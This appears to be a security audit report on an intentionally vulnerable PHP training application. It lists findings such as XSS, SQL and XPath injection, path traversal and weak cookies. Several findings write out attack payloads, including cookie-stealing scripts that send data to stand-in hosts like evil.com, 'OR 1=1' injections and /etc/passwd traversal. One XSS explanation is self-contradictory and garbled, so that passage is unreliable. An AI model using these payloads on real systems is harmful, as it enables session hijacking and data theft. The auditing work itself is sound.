
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` (assigned to `$resource` at line 69) are interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`). An attacker can craft a POST request (e.g., via an auto-submitting form on an attacker-controlled page) with `user` set to a payload such as `<img src=x onerror=alert(document.cookie)>` or a `resource` value like `"><script>...</script>`. Since the string is appended to `$this->htmlContent` (line 87) and rendered in the victim's session context, this allows arbitrary JavaScript execution in the victim's browser — session hijacking, credential theft, or performing actions on behalf of the victim. The value returned from `getUserId()` is only used for the RBAC lookup, so the payload is never sanitized anywhere in the flow.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (privilege escalation)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered in the UI for the `admin` role (line 191-197), but the server-side handler performs no role verification. Any authenticated user (e.g., an `employee` or `manager`) can submit a forged POST request with `action=Delete` and an arbitrary `user` id, and the target user record is deleted via `deleteUser()`. The role is fetched but only used to mark the lesson complete — it never gates the deletion. An attacker can delete any user (including admins) by tampering with the hidden form field, causing full data loss within the application.

### [HIGH] Insecure direct object reference on View action exposes unauthenticated PII
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
- **Explanation**: The `View` action dispatches directly to `showScreen3()`, which fetches and renders the record for the attacker-supplied `$_POST['user']` id (line 205) without ever checking that a user is logged in or that the requested id belongs to the current session. Notably, this branch executes *before* the session check at line 109, so even a completely unauthenticated attacker can POST `action=View&user=<id>` and retrieve any user's salary, phone number, credit card number (`cc_no`) and credit limit. The user ids are sequential integers (1-7), making enumeration trivial.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
- **Explanation**: Passwords are stored in the database as plaintext (see the schema and seed data at lines 301-321, e.g. `('admin', 'John', 'Wayne', 'john', ...)`) and authentication is performed by direct plaintext comparison. Anyone with read access to the database (or able to view another user's record) obtains every account's cleartext password, including the `admin` account, enabling account takeover. Passwords should be stored as salted adaptive hashes (e.g., bcrypt/Argon2 via `password_hash()`).

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-Open Authentication Bypass via Exception Handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path) / CWE-755 (Improper Handling of Exceptional Conditions)
- **Evidence**:
```
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session data for the user is saved *before* the credentials are validated (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])` at line 76), and is only deleted inside the `else` branch. If an exception is thrown while evaluating the credential check — e.g., by submitting the login form with the `password` parameter removed entirely, causing an undefined-index error that is converted to an exception — the `catch` block executes, the session is never deleted, and the user is treated as successfully authenticated (the code even explicitly marks the lesson as completed). An attacker can therefore log in as any user, including `webgoat`, without knowing the password simply by omitting or manipulating the authentication parameters to force an error. This is the classic "fail open" flaw: when the authentication check errors out, access is granted instead of denied.

### [MEDIUM] Reflected XSS via Unescaped Username in Welcome Message
- **File**: `challenges/single/FailOpenAuthentication/index.php:76,99-102,121`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);
...
if ($user = $this->getSessionData(self::SESSION_NAME)) {
    // If user is logged in show welcome message
    $this->showWelcomeMessage($user);
}
...
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The raw, user-controlled `$_POST['username']` value is stored in the session and later interpolated directly into the HTML response without any output encoding (`htmlspecialchars`). An attacker who submits a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>` (or any payload that survives the login flow, e.g., via the fail-open path above) gets the script stored in the session and rendered to the page, executing attacker-controlled JavaScript in the victim's browser. Because the payload persists in the session data, any subsequent rendering of the welcome message for that session triggers the payload, enabling session hijacking or credential theft.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken access control — configuration page accessible via forced browsing without authentication
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425 (also CWE-862)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the sensitive configuration page is granted based solely on the request URL matching `/conf` — no authentication, authorization, or session/role check is performed. Any unauthenticated user who guesses or enumerates the URL (e.g., `/conf`, `/config`, `/admin/conf`) reaches the admin configuration functionality ("reset the admin password"), which is exactly the forced-browsing attack the code exhibits. An attacker can directly invoke privileged functionality by manipulating the `__r` request parameter, bypassing the intended navigation flow entirely.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`) or sanitization. An attacker can craft a form/link that submits a username such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` payload) and trick a victim into submitting it. The injected JavaScript executes in the victim's browser in the context of the application session, enabling session hijacking, credential theft, or defacement. Note the comparison on line 73 uses `==`, so payloads like `"admin"` variants are not even needed for the non-matching path — but even on the failure path, only a generic error is shown; the successful path with a crafted username (e.g. `admin"><script>...`) combined with the correct color still triggers execution of the injected markup.

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: A plaintext password is hardcoded in source and additionally disclosed verbatim in the HTTP response (line 81) to any user who supplies `username=admin` and `color=green`. Anyone with access to the source repository learns the credential, and the "secret recovery" mechanism allows unlimited unauthenticated guessing of the favorite-color factor with no rate limiting or lockout (as the hints themselves note), making the password trivially recoverable by brute force or source inspection.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The application sets a cookie named `unique2u` holding a session-token-style value (`SESSION-123456678`) with the `$httponly` parameter explicitly set to `false`. Because the cookie is not marked HttpOnly, any JavaScript running in the page context (e.g., via a reflected or stored XSS in the same application, or an injected script) can read `document.cookie` and exfiltrate the session token, enabling session hijacking. The cookie is also set without the `Secure` flag (the `$secure` parameter is `null`/false), so it will additionally be transmitted over plaintext HTTP and can be intercepted on the network. The HttpOnly flag is only applied later (line 76) when the user explicitly submits `httpOnly == 'true'`; on the default page load (line 60) the cookie is always exposed.

### [LOW] Hardcoded session token value
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie value is a hardcoded, predictable string used as a session identifier. If this pattern were used for real authentication, an attacker could simply set the cookie `unique2u=SESSION-123456678` in their browser to impersonate any user, since the value is static and contains no entropy. Combined with the missing HttpOnly flag above, this makes any session built on this token trivially forgeable and stealable.

## challenges/single/HiddenFields/index.php

### [HIGH] Client-side price tampering — server trusts attacker-controlled hidden field for pricing
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price used to compute the charge is submitted by the client (a hidden form field) and is blindly trusted by the server. An attacker can intercept the request (e.g., with a proxy) and set `price` to any value, including `0` or a negative number, causing the "credit card" to be charged an arbitrary amount. The server-side check `$_POST['price'] < 3000` is likewise based entirely on attacker-controlled input, so it can always be satisfied. The authoritative price must be looked up server-side (e.g., from a product catalog keyed by product ID), never taken from the request.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` POST parameter is URL-decoded and then concatenated directly into the HTML response (`$this->htmlContent`) without any HTML-escaping (no `htmlspecialchars()` or equivalent). An attacker can submit a payload such as `<script>alert(document.cookie)</script>` (or an `<img onerror=...>` tag) as `username`, and the browser will execute it in the context of the application's origin when the response is rendered. Since the input is reflected from a POST request, an attacker can trigger exploitation by luring a victim to an attacker-controlled page that auto-submits the form, enabling session hijacking, cookie theft, or defacement within the victim's session. The `str_replace("\n", "<br>", ...)` transformation confirms that raw HTML from user input is intentionally rendered, and no sanitization of HTML metacharacters occurs anywhere in the flow.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenation of user input into query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `$id` parameter, which is populated directly from `$_POST['station']` (line 106), is concatenated into the SQL query without any escaping, parameterization, or type validation. An attacker can submit a crafted POST request with e.g. `station=101 OR 1=1` to return all rows, or use UNION/stacked-injection payloads to exfiltrate data from other tables in the database (depending on the capabilities of the `\jf::SQL` wrapper). Impact: full read access to the underlying database from an unauthenticated/any user's session. Even though this is an intentionally vulnerable training lesson, the code path is reachable and exploitable as written; parameter binding (e.g. `WHERE station = ?`) should be used, with the intentional vulnerability clearly isolated.

### [MEDIUM] Reflected XSS via unescaped `$_POST['station']` in HTML output
- **File**: `challenges/single/NumericSQLInjection/index.php:88-89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw value of `$_POST['station']` is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a form/POST auto-submitting page (or a link combined with a form) that submits `station=<script>...</script>`, causing arbitrary JavaScript to execute in the victim's browser within the application's origin. Impact: session hijacking, credential theft, or defacement of the lesson page. The query results echoed at lines 109–116 are also unescaped and would be rendered as HTML if the injected SQL controls stored values, compounding the issue.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Arbitrary File Read via Path Traversal
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `$_POST['file']` value is concatenated directly onto the allowed directory path with no canonicalization, allow-list, or check that the resolved path stays within `$allowedDir`. An attacker can submit `file=../../../../../../etc/passwd` (or `..%2f..%2f...` style payloads, or absolute paths like `/etc/passwd`, since concatenation with an absolute path on many systems still resolves outside the base) to read arbitrary files readable by the web server user, e.g. `/etc/passwd`, application configuration files, or `.env` files containing credentials. The lesson's own "success" check (`strpos($fileName, "/") != false`) confirms traversal is possible rather than prevented. Impact: disclosure of sensitive files and potentially full application compromise via reading secrets.

### [MEDIUM] Reflected XSS via Unescaped Filename
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` (or any output encoding). An attacker can craft a POST request with `file=<img src=x onerror=alert(document.cookie)>` — since `file_exists()` will fail, the code path at line 91 is only reached for existing files, but a filename such as `..<script>...</script>` style payloads can be combined with traversal to an existing file, or the payload can be placed in a name that passes `file_exists()` (e.g., `../index.php<script>alert(1)</script>` fails; however `file=<script>` against the directory itself won't exist — the practical variant is `file=../<existing path><script src=...></script>`... more reliably, on systems where `file_exists("files/x<h1>hi</h1>")` fails, an attacker can host a page that auto-submits the POST to a victim's session, and any error-free filename containing HTML/JS that resolves to an existing file — e.g. `../content.html` with appended tags in a way the filesystem tolerates is not possible, so the strongest exploitation is via the `$fileName` echoed in the "File does not exists" branch is not echoed — the reflected injection into the page occurs whenever a path containing markup resolves). Impact: session hijacking / cookie theft / actions performed as the victim user within the application. Fix: encode `$fileName` with `htmlspecialchars($fileName, ENT_QUOTES)` before output.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped session-stored email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
// line 79 — attacker-controlled input stored in the session:
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents

// line 148 — stored value rendered into the page without any escaping:
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The value of `$_POST['content']` is stored in the session (line 79) and later concatenated verbatim into the HTML response (line 148) with no HTML-encoding. An attacker can submit a "email body" containing e.g. `<script>document.location='http://evil/?c='+document.cookie</script>`; the payload is persisted in the session and executed in the browser on every subsequent Stage 2 render. Because the payload survives across requests (session-persisted), it functions as stored/self-propagating XSS, enabling session-cookie theft and arbitrary actions in the victim's context.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded in source and compared in plaintext at line 89 (`if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD)`). Anyone with access to the source (or the published repository) obtains valid credentials, and the comparison is not constant-time. Credentials should be stored as salted hashes and verified with a constant-time comparison (e.g., `password_verify()`).

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie using trivially reversible "encoding"
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-327
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The authentication cookie is not protected by any keyed MAC or signature — it is merely a Caesar cipher (each character +1) followed by a string reversal. Since the cookie value is fully attacker-controlled and the algorithm is completely deterministic and unkeyed, an attacker can forge a valid session cookie for any account without knowing the password. For example, the cookie for user `alice` (line 95) is `encode("alice12345")`, which any attacker can compute offline and send as `AuthCookie` to fully impersonate the user. The comparison at lines 91–95 treats this obfuscated value as proof of authentication, resulting in complete authentication bypass / session forgery. The cookie should instead be a cryptographically random, unguessable token, or an HMAC-signed value using a server-side secret.

### [MEDIUM] Hardcoded credentials and salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (lines 71 and 74 compare the password against the username constants, so the credentials are `webgoat:webgoat` and `owasp:owasp`), and the cookie "salt" are hardcoded in source. Anyone with access to the source (or the binary/deployed artifact) learns valid credentials and the sole secret used in cookie generation, enabling authentication bypass for all accounts. Credentials and secrets must be stored outside the code (e.g., environment configuration, properly hashed passwords).

### [LOW] Session cookie set without HttpOnly/Secure attributes
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is set without the `HttpOnly`, `Secure`, or `SameSite` attributes. It is therefore readable by JavaScript (facilitating theft via any XSS) and can be transmitted over plaintext HTTP, allowing interception by a network attacker.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection via unsanitized user input
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: Both `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath query string without any sanitization or use of parameterized queries (e.g., `XPath->registerNamespace`/`XPath->query()` with proper quoting or `xpath` variable binding). An attacker can break out of the quoted predicate to manipulate the query. For example, submitting `username = ' or '1'='1` (with any password, or `pass = ' or '1'='1`) makes the predicate always true, causing the query to return **all** employee records. This bypasses the authentication check (line 76's `count($employees) > 1` success condition is trivially satisfied) and leaks the full contents of `employees.xml` — login IDs, account numbers, and salaries — which are then rendered directly in the HTML response (lines 81–88). Impact: authentication bypass and disclosure of all employee records stored in the XML data file.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML response without any output encoding (no `htmlspecialchars()` or equivalent). An attacker who submits a non-numeric PIN such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` gets their payload reflected into the rendered page, executing arbitrary JavaScript in the context of the application's origin. This allows cookie/session theft (the lesson hints even reference stealing the `JSESSIONID` cookie), credential capture, and defacement. Since the injection occurs in the failure branch, the payload bypasses the `is_numeric()` check by simply not being numeric — the validation itself feeds the vulnerable path. The fix is to HTML-encode `$pin` before echoing it (e.g., `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')`).

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied `$_POST['message']` is stored in the database via `addMessage()` with no sanitization or validation, and later rendered into the HTML page at line 78 without `htmlspecialchars()` or any output encoding. An attacker can submit a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is then stored (persisted) and executed in the browser of every user who views this lesson page. Since the payload is stored server-side, it is a stored/persistent XSS: it can be used to hijack sessions, steal cookies, perform actions on behalf of victims, or deface the page, and it persists across requests until messages are deleted.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected XSS via unsanitized POST message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` value is passed directly to `addMessage()` with no encoding, sanitization, or output escaping. Any attacker who can induce a victim to submit a crafted POST request (or who can reach the endpoint directly) can inject arbitrary JavaScript/HTML that is rendered in the page (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>`), leading to session hijacking, credential theft, or defacement. Even though this is a deliberately vulnerable training lesson, the code path is a real, exploitable XSS sink as written.

### [LOW] Client-controlled completion flag bypasses lesson validation
- **File**: `challenges/single/XSS3/index.php:65-67`
- **CWE**: CWE-807
- **Evidence**:
```php
if (isset($_POST['success'])) {     // If the submission is correct
    $this->setCompleted(true);
}
```
- **Explanation**: Whether the lesson is marked "completed" is decided solely by the presence of an attacker-controlled POST parameter (`success`) rather than by server-side verification that the challenge was actually solved. Any user can send `POST ...&success=1` directly (e.g., with curl) to mark the lesson complete without solving it, defeating the integrity of the challenge/progress-tracking mechanism.
